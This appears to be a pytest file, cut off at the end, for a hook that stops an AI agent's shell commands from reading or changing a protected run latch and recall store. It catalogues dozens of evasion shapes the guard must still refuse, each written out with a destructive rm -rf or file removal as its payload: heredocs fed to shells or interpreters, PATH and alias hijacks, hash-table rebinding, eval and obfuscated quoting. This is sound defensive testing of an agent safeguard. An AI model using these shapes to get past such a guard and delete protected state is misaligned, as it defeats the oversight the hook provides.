    """The reason quotes the segment, says the model may read the latch but not
    change it, that a Bash command that names it is refused, a read included,
    and how to read it, then ends with the note for the person (AC-33). It
    gives no recipe for changing the latch (PR 3 review D1): the pinned `latch`
    and `unlatch` calls are exempt by path, so a reason that named them would
    hand the model the one way past the rule it was just told not to take."""
    latch = latch_world.latch.as_posix()
    reason = _assert_latch_denied(*_bash(latch_world, f"rm -f {latch}"), latch_world.latch)

    # Quoted as the guard cuts it: a Windows runner's tmp path is long enough
    # that the 160-character cut falls inside the latch path.
    assert f"segment {guard_module._shown('rm -f ' + latch)} names the run latch and may change it." in reason
    assert "the model's tool calls may read it but not change it" in reason
    assert "a Bash or Monitor command that names it is refused, a read included" in reason
    assert "read it with the Read tool, or list it with the Glob tool; the guard leaves those alone" in reason
    for gone in ("plain read", "pipeline of such reads", "`cat`"):
        assert gone not in reason, f"the deny still says {gone!r}"
    for recipe in ("unlatch", "mem_recall.py", "`latch` writes"):
        assert recipe not in reason, f"the deny names {recipe!r}"


_NAMED_CHECK = "        if names(spelled[start:end]):\n            return \"\"\n"
# The store rule's lexer reading of the whole command, which finds a name the split reading finds as well.
_WHOLE_READING = (
    "        for segment, why in _whole_simple_commands(reading, command, lambda text: text):\n",
    "        for segment, why in ():\n",
)
_NAME_PASSED = "                name=state_path.name,\n"


def test_mutant_without_the_named_check_lets_a_read_through(latch_world: _StoreWorld, tmp_path: Path) -> None:
    """Twin: drop the check that a command bash runs names the latch, with the
    lexer's reading of the whole command the store rule makes beside it
    (_whole_simple_commands), and a read of it, and a removal too, pass as a
    name bash runs no command on; the check is what refuses them, while a name
    only a comment holds passes either way."""
    mutant = _write_mutant_multi(tmp_path, "no_named_check", [(_NAMED_CHECK, "        pass\n"), _WHOLE_READING])
    latch = latch_world.latch.as_posix()

    _assert_allowed(*_bash(latch_world, f"cat {latch}", hook=mutant))
    _assert_allowed(*_bash(latch_world, f"rm -f {latch}", hook=mutant))
    _assert_latch_denied(*_bash(latch_world, f"cat {latch}"), latch_world.latch)
    _assert_allowed(*_bash(latch_world, f"echo sample # {latch}"))


def test_mutant_without_the_file_name_lets_a_cd_reach_the_latch(
    latch_world: _StoreWorld, tmp_path: Path
) -> None:
    """Twin: stop passing the latch's file name and a `cd` into its folder
    followed by `rm .mem-state.json` passes, while the path itself is still
    denied; the name rule is what closes the `cd` form."""
    mutant = _write_mutant(tmp_path, "no_file_name", _NAME_PASSED, "")
    command = f"cd {_LATCH_DIR} && rm -f .mem-state.json"

    _assert_allowed(*_bash(latch_world, command, hook=mutant))
    _assert_latch_denied(*_bash(latch_world, command), latch_world.latch)
    _assert_latch_denied(
        *_bash(latch_world, f"rm -f {latch_world.latch.as_posix()}", hook=mutant), latch_world.latch
    )


# --- Text handed to a shell, read a second time ------------------------------------
# A payload a shell runs names the latch or the store with a quote beside a glob, a separator (`;`, `&&`, `||`, `|`)
# inside the payload or inside another quoted argument, a `find -exec sh -c ... \;`, a trailing comment that holds an
# apostrophe, a variable handed to eval, an ANSI-C quote inside the payload and a prompt bash expands under `set -x`
# among them. Each is refused, and real bash removes the file each one names; a copy of the guard that reads no word a
# second time (_inner_words), and one that reads no payload as a command of its own (_payloads_below), each let one
# through.
_SECOND_READING_COPIES = {
    "a-word-read-again": [("        inner = _hands_text_to_a_shell(command)\n", "        inner = False\n")],
    "a-payload-read-again": [
        (
            "        for payload in _payloads_below(text, depth):\n            found = _store_segment(\n",
            "        for payload in ():\n            found = _store_segment(\n",
        )
    ],
}


def _second_readings() -> dict[str, tuple[str, str]]:
    """Each command, with what it removes: the latch or the store's sample file."""
    cases: dict[str, tuple[str, str]] = {}
    for kept, spelled in (("latch", f'{_LATCH_DIR}/".mem"*'), ("store", '~/.ultracode-goal/"re"c*/sample.jsonl')):
        for name, command in {
            "a-shell-payload": f"bash -c 'rm -f {spelled}'",
            "a-separator-in-the-payload": f"bash -c 'true; rm -f {spelled}'",
            "an-and-in-the-payload": f"eval 'cd . && rm -f {spelled}'",
            "an-or-in-the-payload": f"bash -c 'false || rm -f {spelled}'",
            "a-pipe-in-the-payload": f"bash -c 'echo sample | rm -f {spelled}'",
            "a-separator-piped-into-a-shell": f"printf '%s\\n' 'true; rm -f {spelled}' | bash",
            "a-separator-in-another-quoted-argument": f"rm -f 'sample;tail' {spelled}",
            "a-find-exec": f"find . -maxdepth 0 -exec sh -c 'rm -f {spelled}' \\;",
            "a-trailing-comment-with-an-apostrophe": f"bash -c 'rm -f {spelled}' # it's the sample",
        }.items():
            cases[f"{name}-{kept}"] = (command, kept)
    cases["a-variable-handed-to-eval-store"] = ("x='rm -f ~/.ultracode-goal/\"re\"c*/sample.jsonl'; eval \"$x\"", "store")
    cases["a-prompt-under-xtrace-store"] = ("PS4='$(rm -f ~/.ultracode-goal/\"re\"c*/sample.jsonl)'; set -x; :", "store")
    cases["an-ansi-c-quote-in-the-payload-latch"] = (f"bash -c \"rm -f {_LATCH_DIR}/\\$'\\\\x2e'mem-state.json\"", "latch")
    cases["an-ansi-c-quote-in-the-payload-store"] = ("bash -c \"rm -f ~/.ultracode-goal/\\$'\\\\x72'ecall/sample.jsonl\"", "store")
    return cases


@pytest.mark.skipif(shutil.which("bash") is None, reason="bash is not installed, so there is no bash to hold the reading against")
def test_text_handed_to_a_shell_is_read_a_second_time(latch_world: _StoreWorld, tmp_path: Path) -> None:
    store_file = latch_world.store / "sample.jsonl"
    cases = _second_readings()
    state = latch_world.latch.read_bytes()

    wrong = []
    bash = shutil.which("bash")
    for name, (command, kept) in cases.items():
        store_file.write_text("{}\n", encoding="utf-8")
        subprocess.run(
            [bash, "--norc", "--noprofile", "-c", command],
            cwd=latch_world.cwd,
            env={"PATH": "/usr/bin:/bin", "HOME": str(latch_world.home), "LC_ALL": "C"},
            timeout=60,
            capture_output=True,
        )
        if (latch_world.latch if kept == "latch" else store_file).exists():
            wrong.append(f"{name}: bash removes no {kept} for {command!r}")
        latch_world.latch.write_bytes(state)
    store_file.write_text("{}\n", encoding="utf-8")

    for name, (command, _kept) in cases.items():
        code, out = _bash(latch_world, command)
        if code != 2:
            wrong.append(f"{name}: let through")
        else:
            _assert_latch_denied(code, out, latch_world.latch)
    for reading, edits in _SECOND_READING_COPIES.items():
        mutant = _write_mutant_multi(tmp_path, reading, edits)
        let_through = [name for name, (command, _kept) in cases.items() if _bash(latch_world, command, hook=mutant)[0] != 2]
        if not let_through:
            wrong.append(f"a copy of the guard without {reading} still refuses every command")
    assert wrong == []


def test_an_interpreter_body_is_no_shell_text_beside_a_hand_off(latch_world: _StoreWorld) -> None:
    """A heredoc body fed to a program that is no shell is that program's input, never text a shell runs, whatever
    later command may hand text to one: Python whose quoting bash cannot read is let through beside a runner whose word
    may be a shell, a `bash -c` or a parameter as the command word, and the same body is refused where a shell runs
    it."""
    body = "names = load(sample)[\"inputs\"][\".sample/notes\"][\"entries\"]\nold = '''it's'''\n"
    allowed = {
        "beside-a-runner": f"python3 - <<'EOF'\n{body}EOF\nuv run pytest $T/test_sample.py",
        "beside-a-shell-payload": f"python3 - <<'EOF'\n{body}EOF\nbash -c 'ls'",
        "beside-a-parameter-command": f"python3 - <<'EOF'\n{body}EOF\n$RUNNER sample",
        "with-a-hand-off-on-its-own-line": f"python3 - <<'EOF' && bash -c 'ls'\n{body}EOF",
    }
    refused = {
        "a-body-a-shell-runs": f"bash <<'EOF'\n{body}EOF",
        "a-body-piped-into-a-shell": f"cat <<'EOF' | bash\n{body}EOF",
    }
    wrong = []
    for name, command in allowed.items():
        code, out = _bash(latch_world, command)
        if (code, out) != (0, None):
            wrong.append(f"{name}: refused ({out})")
    for name, command in refused.items():
        code, out = _bash(latch_world, command)
        reason = (out or {}).get("hookSpecificOutput", {}).get("permissionDecisionReason", "")
        if code != 2 or not reason.startswith("Cross-Session Recall guard: "):
            wrong.append(f"{name}: {code} ({reason[:160]})")
    assert wrong == []


def test_the_text_a_shell_runs_is_found_beside_a_data_body(latch_world: _StoreWorld) -> None:
    """Beside a `cat` heredoc whose body is data, the latch rule finds the text a shell runs in the command as written,
    not in the command without that body, whose heredoc operator no delimiter line then ends: Python whose backquotes
    hold an unclosed quote is let through, and a shell's payload that removes the latch is refused."""
    latch = latch_world.latch.as_posix()
    data = "cat >> notes.md <<'EOF'\nDone.\nEOF"
    allowed = "python3 - <<'EOF'\nnote = \"\"\"Run `ls` then\n`sample:**\"\"\"\nprint(note)\nEOF\n" + data
    _assert_allowed(*_bash(latch_world, allowed))
    _assert_latch_denied(*_bash(latch_world, f"{data}\nbash -c 'rm -f {latch}'"), latch_world.latch)
# A command that names the latch is refused, a read included, whatever bash
# command names it; a command is read as written and with its line
# continuations taken out; and a heredoc body a known interpreter other than a
# shell runs changes nothing a later `cat` or `tee` runs, while the paths it
# names still count.


def _bash_readings(world: _StoreWorld) -> dict[str, tuple[str, str]]:
    """Each case: the rule that refuses it (`latch`, `store`) or `allow`, and its command."""
    latch = world.latch.as_posix()
    report = _report(world)
    return {
        "a-case-pattern": ("latch", f"case cat in cat) rm -f {latch};; esac"),
        "a-for-variable": ("latch", f'for cat in {latch}; do rm -f "$cat"; done'),
        "a-select-variable": ("latch", f'select cat in {latch}; do rm -f "$cat"; break; done'),
        "a-test-in-an-if": ("latch", f"if [ -e {latch} ]; then echo present; fi"),
        "a-read-in-a-subshell": ("latch", f"(cat {latch})"),
        "a-read-piped-into-tee": ("latch", f"cat {latch} | tee {world.tmp.as_posix()}/sample.txt"),
        "the-latch-name-split-by-a-continuation": ("latch", f"rm -f {world.impl.as_posix()}/.mem-sta\\\nte.json"),
        "the-store-split-by-a-continuation": ("store", f"cat {world.home.as_posix()}/.ultracode-goal/rec\\\nall/x.jsonl"),
        "an-interpreter-heredoc-that-removes-the-latch": ("latch", f"python3 - <<'EOF'\nimport os\nos.remove({latch!r})\nEOF"),
        "a-quoted-pipe-in-a-pattern": ("latch", f"grep -E 'run_id|recall' {latch}"),
        "a-test-then-an-echo": ("latch", f"[ -e {latch} ] && echo present"),
        "a-read-then-a-pipeline-of-other-work": ("latch", f"cat {latch}; git log --oneline | head -3"),
        "a-latch-name-after-an-interpreter-heredoc": (
            "allow",
            f"python3 - <<'EOF'\nsample=1\nEOF\ncat >> {report} <<'EOF'\nThe latch is .mem-state.json.\nEOF",
        ),
        "a-store-path-after-an-interpreter-heredoc": (
            "allow",
            f"node <<'EOF'\nsample=1\nEOF\ncat >> {report} <<'EOF'\nThe store is {world.s}.\nEOF",
        ),
    }


@pytest.mark.parametrize(
    "name",
    [
        "a-case-pattern",
        "a-for-variable",
        "a-select-variable",
        "a-test-in-an-if",
        "a-read-in-a-subshell",
        "a-read-piped-into-tee",
        "the-latch-name-split-by-a-continuation",
        "the-store-split-by-a-continuation",
        "an-interpreter-heredoc-that-removes-the-latch",
        "a-quoted-pipe-in-a-pattern",
        "a-test-then-an-echo",
        "a-read-then-a-pipeline-of-other-work",
        "a-latch-name-after-an-interpreter-heredoc",
        "a-store-path-after-an-interpreter-heredoc",
    ],
)
def test_csr_a_command_read_as_bash_reads_it(latch_world: _StoreWorld, name: str) -> None:
    rule, command = _bash_readings(latch_world)[name]
    code, out = _bash(latch_world, command)
    if rule == "latch":
        _assert_latch_denied(code, out, latch_world.latch)
    elif rule == "store":
        _assert_mem_denied(code, out)
    else:
        _assert_allowed(code, out)


# --- Heredoc bodies that are data (issue #176) -----------------------------------
# A body bash only hands to `cat` or `tee` is data, so the latch and store rules
# read the command without it. Every shape where bash can run the body, or
# where the reading cannot vouch for where a body ends, is read as before.

# A gate report appended from the latch's own folder. `(rule 2).**` holds
# `.**`, a dot glob that matches the latch there; the table's `|` made the
# command count as piped; the apostrophes do not tokenize.
_REPORT_BODY = (
    "### (2) What the parser checks\n"
    "\n"
    "- **Two inputs, one parser.** The file form goes through `read_file`, "
    "the text form goes through `read_text`. Neither skips the parser.\n"
    "- **Each checks the header first (rule 2).** The reply's "
    "type is `Refused`, which `check_header` returns for the service's 403.\n"
    "\n"
    "| # | Mutant | Result |\n"
    "| --- | --- | --- |\n"
    "| 0 | the early return | KILLED |\n"
)


def _report(world: _StoreWorld) -> str:
    return (world.tmp / "test-artifacts" / "automation-summary-1-1.md").as_posix()


@pytest.mark.parametrize(
    "opener,closer",
    [
        ("cat >> {report} <<'EOF'", "EOF"),
        ('cat >> {report} <<"EOF"', "EOF"),
        ("cat >> {report} <<\\EOF", "EOF"),
        ("cat >> {report} <<-'EOF'", "\tEOF"),
        ("cat > {report} << 'EOF'", "EOF"),
        ("tee -a {report} <<'EOF'", "EOF"),
        ("LC_ALL=C cat >> {report} <<'EOF'", "EOF"),
    ],
    ids=["single-quoted", "double-quoted", "escaped", "dash", "spaced", "tee", "safe-assignment"],
)
def test_csr_quoted_heredoc_report_from_the_latch_folder_passes(
    latch_world: _StoreWorld, opener: str, closer: str
) -> None:
    """Issue #176: a markdown report appended with a quoted heredoc, from the
    latch's own folder, passes. Its body is data handed to `cat` or `tee`."""
    command = f"{opener.format(report=_report(latch_world))}\n{_REPORT_BODY}{closer}"
    _assert_allowed(*_bash(latch_world, command, cwd=latch_world.impl))


@pytest.mark.parametrize(
    "before,after",
    [
        ("", "grep -c $'\\u2014' {report}; git -C {worktree} status --porcelain | wc -l"),
        ("", "grep -cE 'KILLED|SURVIVED' {report}"),
        ("", "export LC_ALL=C"),
        ("", "echo $((1 + 2))"),
        ("", 'for f in {report}; do wc -l "$f"; done'),
        ("", 'g() {{ wc -l "$1"; }}; g {report} | cat'),
        ("", "{{ echo done; }} | wc -l"),
        ("git -C {worktree} log --oneline | head -1\n", ""),
        ("ls | wc -l; ", ""),
    ],
    ids=[
        "count-then-status-piped",
        "quoted-alternation",
        "export",
        "arithmetic",
        "loop",
        "function",
        "group-piped",
        "pipe-on-a-line-before",
        "pipe-before-a-separator",
    ],
)
def test_csr_report_append_beside_other_commands_passes(latch_world: _StoreWorld, before: str, after: str) -> None:
    """Issue #176 as reported: the append was followed, on the line after its
    delimiter, by a count of the report and a `git status` piped to `wc -l`.
    A pipe in another pipeline cannot reach the body, and what runs after the
    sink cannot change what it ran, so the body stays data."""
    names = {"report": _report(latch_world), "worktree": (latch_world.impl / ".gate-worktree-1-1").as_posix()}
    command = f"{before.format(**names)}cat >> {names['report']} <<'EOF'\n{_REPORT_BODY}EOF"
    if after:
        command += f"\n{after.format(**names)}"
    _assert_allowed(*_bash(latch_world, command, cwd=latch_world.impl))


def test_csr_the_report_body_still_denies_where_bash_runs_it(latch_world: _StoreWorld) -> None:
    """Twin of the passes above: the same body fed to a shell, piped onward
    (on its operator's line, past the body from a line ending in `|`, or from
    a group around it), with command lookup changed before it, or with nothing
    that makes it a heredoc's body, is read as commands, and its `.**` names
    the latch from its folder."""
    report = _report(latch_world)
    for command in (
        f"bash <<'EOF'\n{_REPORT_BODY}EOF",
        f"cat <<'EOF' | sh\n{_REPORT_BODY}EOF",
        f"cat <<'EOF' |\n{_REPORT_BODY}EOF\nsh",
        f"{{ echo start; cat <<'EOF'\n{_REPORT_BODY}EOF\n}} | sh",
        f"export PATH=/tmp/evil:$PATH\ncat >> {report} <<'EOF'\n{_REPORT_BODY}EOF",
        f"echo start > {report}\n{_REPORT_BODY}",
    ):
        reason = _assert_latch_denied(*_bash(latch_world, command, cwd=latch_world.impl), latch_world.latch)
        assert "names the run latch and may change it." in reason


def test_csr_unquoted_heredoc_prose_passes_and_its_substitutions_are_read(latch_world: _StoreWorld) -> None:
    """An unquoted delimiter: the body's plain text is data, while each
    substitution bash runs in it is read as a command."""
    report = _report(latch_world)
    body = "Run at $(date -u), by `whoami`; costs $5.\n| a | b |\nThe latch is .mem-state.json, it's kept.\n"
    _assert_allowed(*_bash(latch_world, f"cat > {report} <<EOF\n{body}EOF", cwd=latch_world.impl))
    _assert_latch_denied(
        *_bash(latch_world, f"cat > {report} <<EOF\n{body}$(rm -f .mem-state.json)\nEOF", cwd=latch_world.impl),
        latch_world.latch,
    )


def _heredoc_bypasses(target: str, out: str) -> dict[str, str]:
    """Commands where bash changes `target` outside any data body: each must
    be denied. `out` is a harmless file to write."""
    change = f"rm -rf {target}"
    return {
        # A command that runs what it reads.
        "bash": f"bash <<'EOF'\n{change}\nEOF",
        "sh-s": f"sh -s <<'EOF'\n{change}\nEOF",
        "zsh": f"zsh <<'EOF'\n{change}\nEOF",
        "dash": f"dash <<'EOF'\n{change}\nEOF",
        "ksh": f"ksh <<'EOF'\n{change}\nEOF",
        "python3": f"python3 - <<'EOF'\nimport shutil\nshutil.rmtree('{target}')\nEOF",
        "node": f"node <<'EOF'\nrequire('fs').rmSync('{target}', {{recursive: true}})\nEOF",
        "perl": f"perl <<'EOF'\nunlink '{target}';\nEOF",
        "ruby": f"ruby <<'EOF'\nFile.delete('{target}')\nEOF",
        "php": f"php <<'EOF'\n<?php unlink('{target}');\nEOF",
        "uv-run-python": f"uv run python - <<'EOF'\nimport os; os.remove('{target}')\nEOF",
        "xargs": f"xargs rm -rf <<'EOF'\n{target}\nEOF",
        "source-stdin": f"source /dev/stdin <<'EOF'\n{change}\nEOF",
        "dot-stdin": f". /dev/stdin <<'EOF'\n{change}\nEOF",
        "git-apply": f"git apply <<'EOF'\n--- a{target}\n+++ /dev/null\nEOF",
        "patch": f"patch -p0 <<'EOF'\n--- {target}\n+++ /dev/null\nEOF",
        "ed": f"ed -s <<'EOF'\n!{change}\nq\nEOF",
        "sed-f": f"sed -f - {out} <<'EOF'\nw {target}\nEOF",
        "awk-f": f"awk -f - <<'EOF'\nBEGIN {{ system(\"{change}\") }}\nEOF",
        "sqlite3": f"sqlite3 <<'EOF'\n.shell {change}\nEOF",
        "while-read": f"while read -r line; do eval \"$line\"; done <<'EOF'\n{change}\nEOF",
        "env-cat": f"env cat <<'EOF'\n{change}\nEOF",
        "path-assignment": f"PATH=/tmp/evil:$PATH cat <<'EOF'\n{change}\nEOF",
        "function-named-cat": f"cat() {{ bash; }}; cat <<'EOF'\n{change}\nEOF",
        # Command lookup changed before the sink, or after it where a loop or
        # a function runs the sink again.
        "path-on-a-line-before": f"PATH=/tmp/evil:$PATH\ncat <<'EOF'\n{change}\nEOF",
        "export-before": f"export PATH=/tmp/evil:$PATH; cat <<'EOF'\n{change}\nEOF",
        "alias-before": f"shopt -s expand_aliases\nalias cat=bash\ncat <<'EOF'\n{change}\nEOF",
        "hash-before": f"hash -p /bin/bash cat; cat <<'EOF'\n{change}\nEOF",
        "hash-entry-default": f": ${{BASH_CMDS[cat]=/bin/bash}}\ncat <<'EOF'\n{change}\nEOF",
        "hash-entry-substitution": f"BASH_CMDS[cat]=$(command -v bash)\ncat <<'EOF'\n{change}\nEOF",
        "path-substitution": f"PATH=$(echo /tmp/evil):$PATH\ncat <<'EOF'\n{change}\nEOF",
        "path-substitution-blank": f"PATH=$(printf %s /tmp/evil):$PATH\ncat <<'EOF'\n{change}\nEOF",
        "arithmetic-assignment": f"[[ 1 -eq PATH=1 ]]\ncat <<'EOF'\n{change}\nEOF",
        # A rebinding with no `=`: the hash array hit by an increment or a
        # compound assignment in an arithmetic context (issue finding on main's
        # detector), which _HEREDOC_ASSIGNS, needing a `=`, could not see.
        "hash-entry-increment": f"[[ 0 -eq BASH_CMDS[cat]++ ]]\ncat <<'EOF'\n{change}\nEOF",
        "hash-entry-preincrement": f"[[ 1 -eq ++BASH_CMDS[cat] ]]\ncat <<'EOF'\n{change}\nEOF",
        "hash-entry-minus": f"[[ 0 -ne BASH_CMDS[cat]-=-1 ]]\ncat <<'EOF'\n{change}\nEOF",
        "hash-entry-times": f"[[ 1 -ne BASH_CMDS[tee]*=1 ]]\ncat <<'EOF'\n{change}\nEOF",
        "hash-entry-subscript": f"echo ${{a[BASH_CMDS[cat]++]}}\ncat <<'EOF'\n{change}\nEOF",
        "hash-entry-default-colon": f": ${{BASH_CMDS[cat]:=/bin/bash}}\ncat <<'EOF'\n{change}\nEOF",
        "path-between-sinks": f"cat > {out} <<'A'\nnotes\nA\nPATH=/tmp/evil:$PATH\ncat <<'B'\n{change}\nB",
        "for-loop-path-after": f"for i in 1 2; do\ncat <<'EOF'\n{change}\nEOF\nPATH=/tmp/evil:$PATH\ndone",
        "while-loop-path-after": f"while :; do\ncat <<'EOF'\n{change}\nEOF\nPATH=/tmp/evil:$PATH\ndone",
        "function-run-after-path": f"f() {{\ncat <<'EOF'\n{change}\nEOF\n}}\nPATH=/tmp/evil:$PATH\nf",
        # The body handed on to a shell.
        "piped-to-sh": f"cat <<'EOF' | sh\n{change}\nEOF",
        "piped-after-the-body": f"cat <<'EOF' |\n{change}\nEOF\nsh",
        "piped-after-a-comment": f"cat <<'EOF' | # run it\n{change}\nEOF\n\nsh",
        "piped-with-stderr": f"cat <<'EOF' |&\n{change}\nEOF\nsh",
        "continued-into-a-pipe": f"cat <<'EOF' \\\n| sh\n{change}\nEOF",
        "second-operator-piped": f"cat > {out} <<'A'; cat <<'B' |\nnotes\nA\n{change}\nB\nsh",
        "group-piped": f"{{ echo start; cat <<'EOF'\n{change}\nEOF\n}} | bash",
        "group-on-its-own-line-piped": f"{{\ncat <<'EOF'\n{change}\nEOF\n}} | sh",
        "subshell-piped": f"(\ncat <<'EOF'\n{change}\nEOF\n) | sh",
        "if-piped": f"if true; then\ncat <<'EOF'\n{change}\nEOF\nfi | sh",
        "while-piped": f"while :; do\ncat <<'EOF'\n{change}\nEOF\nbreak\ndone | sh",
        "function-piped": f"f() {{\ncat <<'EOF'\n{change}\nEOF\n}}\nf | sh",
        "function-keyword-piped": f"function f {{\ncat <<'EOF'\n{change}\nEOF\n}}\nf | sh",
        "coprocess": f"coproc {{\ncat <<'EOF'\n{change}\nEOF\n}}\nsh <&${{COPROC[0]}}",
        "process-substitution": f"cat <<'EOF' > >(sh)\n{change}\nEOF",
        # An unquoted body runs its substitutions.
        "unquoted-substitution": f"cat > {out} <<EOF\nnote $({change})\nEOF",
        "unquoted-backticks": f"cat > {out} <<EOF\nnote `{change}`\nEOF",
        "unquoted-arithmetic": f"cat > {out} <<EOF\n$(( $({change}) + 1 ))\nEOF",
        "unquoted-parameter": f"cat > {out} <<EOF\n${{x:-$({change})}}\nEOF",
        "unquoted-over-lines": f"cat > {out} <<EOF\nnote $(true\n{change})\nEOF",
        "unquoted-dash": f"cat > {out} <<-EOF\n\tnote $({change})\n\tEOF",
        # The target as the data sink's own output.
        "cat-into-it": f"cat > {target} <<'EOF'\n{{}}\nEOF",
        "cat-appending-to-it": f"cat >> {target} <<'EOF'\n{{}}\nEOF",
        "tee-into-it": f"tee {target} <<'EOF'\n{{}}\nEOF",
        # A command after the delimiter line.
        "after-the-delimiter": f"cat > {out} <<'EOF'\nnotes\nEOF\n{change}",
        "after-a-dash-delimiter": f"cat > {out} <<-'EOF'\n\tnotes\n\tEOF\n{change}\nEOF",
        "after-two-bodies": f"cat > {out} <<'A'; cat >> {out} <<'B'\none\nA\ntwo\nB\n{change}",
        # A line that only resembles a delimiter keeps the body going, so a
        # code body runs on over what reads as the next body.
        "trailing-space": f"bash <<'A'; cat > {out} <<'B'\nx\nA \n{change}\nB\nA\nB",
        "tab-without-dash": f"bash <<'A'; cat > {out} <<'B'\nx\n\tA\n{change}\nB\nA\nB",
        "carriage-return": f"bash <<'A'; cat > {out} <<'B'\nx\nA\r\n{change}\nB\nA\nB",
        # An unquoted body joins a line ending in a backslash to the next.
        "line-continuation": f"cat > {out} <<EOF\nnotes\nEO\\\nF\n{change}\nEOF",
        # A `<<` that is no heredoc.
        "single-quoted-operator": f"cat '{out} <<EOF'\n{change}\nEOF",
        "double-quoted-operator": f'cat "{out} <<EOF"\n{change}\nEOF',
        "escaped-operator": f"cat \\<<EOF\n{change}\nEOF",
        "here-string": f"cat <<<EOF\n{change}\nEOF",
        "comment": f"cat {out} # see <<EOF\n{change}\nEOF",
        "arithmetic": f"cat {out}$(( 1 <<EOF ))\n{change}\nEOF",
        "arithmetic-command": f"(( n = 1 <<EOF )); cat {out}\n{change}\nEOF",
        "test": f"[[ -f {out} <<EOF ]] || cat\n{change}\nEOF",
        # bash ends a body inside a substitution early, at `EOF)`.
        "command-substitution": f"x=$(cat <<'EOF'\ndata\nEOF)\n{change}\nEOF\n)",
        "quoted-substitution": f"cat \"$(cat <<'EOF'\n{out}\nEOF)\"\n{change}\nEOF\n)\"",
        "backticks": f"x=`cat <<'EOF'\ndata\nEOF`\n{change}",
        # No delimiter line: the reading cannot vouch for the body.
        "unterminated": f"cat > {out} <<'EOF'\nnotes\n{change}",
    }


_HEREDOC_BYPASSES = tuple(_heredoc_bypasses("/t", "/o"))


@pytest.mark.parametrize("name", _HEREDOC_BYPASSES)
def test_csr_heredoc_that_bash_can_run_still_names_the_latch(latch_world: _StoreWorld, name: str) -> None:
    """Issue #176, fail closed: leaving a body out is the direction that can
    let a change through, so every shape where bash runs the body, or runs
    what follows a body, or where the reading is unsure, still denies."""
    out = (latch_world.tmp / "notes.md").as_posix()
    command = _heredoc_bypasses(latch_world.latch.as_posix(), out)[name]
    reason = _assert_latch_denied(*_bash(latch_world, command), latch_world.latch)
    assert "names the run latch and may change it." in reason


@pytest.mark.parametrize("name", _HEREDOC_BYPASSES)
def test_csr_heredoc_that_bash_can_run_still_names_the_store(store_world: _StoreWorld, name: str) -> None:
    """Issue #176: the store rule reads heredocs the same way as the latch
    rule, so each shape is denied on the store too."""
    out = (store_world.tmp / "notes.md").as_posix()
    command = _heredoc_bypasses(store_world.s, out)[name]
    reason = _assert_latch_denied(*_bash(store_world, command), store_world.latch)
    assert f"names the recall store {store_world.store}" in reason


def test_csr_quoted_heredoc_that_mentions_the_store_passes(store_world: _StoreWorld) -> None:
    """Issue #176, the store rule's half: a report that quotes the store path
    in a data body passes; the claude-mem rule still reads every body."""
    out = (store_world.tmp / "notes.md").as_posix()
    body = f"The run store is {store_world.s}, and its records sit in {store_world.s}/runs.\n"
    _assert_allowed(*_bash(store_world, f"cat >> {out} <<'EOF'\n{body}EOF"))
    _assert_allowed(*_bash(store_world, f"tee {out} <<'EOF'\n{body}EOF"))
    code, out_json = _bash(store_world, f"cat >> {out} <<'EOF'\nclaude-mem kept ~/.claude-mem\nEOF")
    assert "reaches into '.claude-mem'" in _assert_latch_denied(code, out_json, store_world.latch)


@pytest.mark.parametrize(
    "command,expected",
    [
        ("cat > f <<'EOF'\na | b\nEOF\nls", "cat > f <<'EOF'\nls"),
        ("cat > f <<-EOF\n\tnow $(date) and `id` | x\n\tEOF\n", "cat > f <<-EOF\n$(date)\n`id`\n"),
        ("cat <<A; tee g <<'B'\none\nA\ntwo\nB\necho after", "cat <<A; tee g <<'B'\necho after"),
        ("cat <<'A'; bash <<'B'\none\nA\ntwo\nB", "cat <<'A'; bash <<'B'\ntwo\nB"),
        ("cat > f <<EOF\n${x:-a} $[1] and ) later\nEOF", "cat > f <<EOF\n${x:-a}\n$[1]\n"),
        ("bash <<'EOF'\nrm x\nEOF", None),
        ("cat <<'EOF' | sh\nrm x\nEOF", None),
        ("cat <<'EOF'\nrm x", None),
        ("x=$(cat <<'EOF'\nrm x\nEOF\n)", None),
        ("case $1 in a) cat <<'EOF'\nrm x\nEOF\n;; esac", None),
        ("for f in a; do cat <<'EOF'\nrm x\nEOF\ndone", None),
        ("cat > f <<'EOF'\na\nEOF\nls | wc -l", "cat > f <<'EOF'\nls | wc -l"),
        ("cat <<'EOF' |\nrm x\nEOF\nsh", None),
        ("cat <<'A' | sh\nrm x\nA\ncat > f <<'B'\nnotes\nB", "cat <<'A' | sh\nrm x\nA\ncat > f <<'B'\n"),
        ("{\ncat <<'EOF'\nrm x\nEOF\n} | sh", None),
        ("export A=1\ncat <<'EOF'\nrm x\nEOF", None),
        ("cat <<'EOF'\nrm x\nEOF\nexport A=1", "cat <<'EOF'\nexport A=1"),
        ("cat <<'EOF'\nrm x\nEOF\nfor f in a; do :; done", "cat <<'EOF'\nfor f in a; do :; done"),
        ("PATH=$(echo /x):$PATH\ncat <<'EOF'\nrm x\nEOF", None),
        ("ls --format=long\ncat > f <<'EOF'\na\nEOF", "ls --format=long\ncat > f <<'EOF'\n"),
    ],
    ids=[
        "quoted",
        "unquoted-dash",
        "two-sinks",
        "sink-then-shell",
        "unquoted-closers",
        "shell",
        "piped",
        "unterminated",
        "substitution",
        "case",
        "loop",
        "pipe-on-a-later-line",
        "piped-past-the-body",
        "piped-then-data",
        "group-piped",
        "rebinding-before",
        "rebinding-after",
        "loop-after",
        "assignment-with-a-blank-before",
        "option-before",
    ],
)
def test_csr_heredoc_data_reading(guard_module, command: str, expected: str | None) -> None:
    """What the latch and store rules read of a command: a data body left out,
    of an unquoted one only its substitutions (each up to the body's last
    closer), any other body kept, and the command as it is wherever bash may
    run every body or the reading is unsure (None)."""
    assert guard_module._without_heredoc_data(command) == (command if expected is None else expected)


_SINK_CHECK = "        if not _heredoc_sink(heredoc.head):\n            continue\n"
_QUOTED_CHECK = "        if not heredoc.quoted:\n"


def test_mutant_any_command_as_a_sink_runs_a_shell_body(latch_world: _StoreWorld, tmp_path: Path) -> None:
    """Twin: take every heredoc's command for a data sink and `bash <<'EOF'`
    hides the `rm` it runs, while the report still passes; the sink check is
    what keeps the shell's body a command."""
    mutant = _write_mutant(tmp_path, "any_sink", _SINK_CHECK, "")
    command = f"bash <<'EOF'\nrm -f {latch_world.latch.as_posix()}\nEOF"

    _assert_allowed(*_bash(latch_world, command, hook=mutant))
    _assert_latch_denied(*_bash(latch_world, command), latch_world.latch)
    report = f"cat >> {_report(latch_world)} <<'EOF'\n{_REPORT_BODY}EOF"
    _assert_allowed(*_bash(latch_world, report, cwd=latch_world.impl, hook=mutant))


def test_mutant_unquoted_read_as_quoted_hides_a_substitution(latch_world: _StoreWorld, tmp_path: Path) -> None:
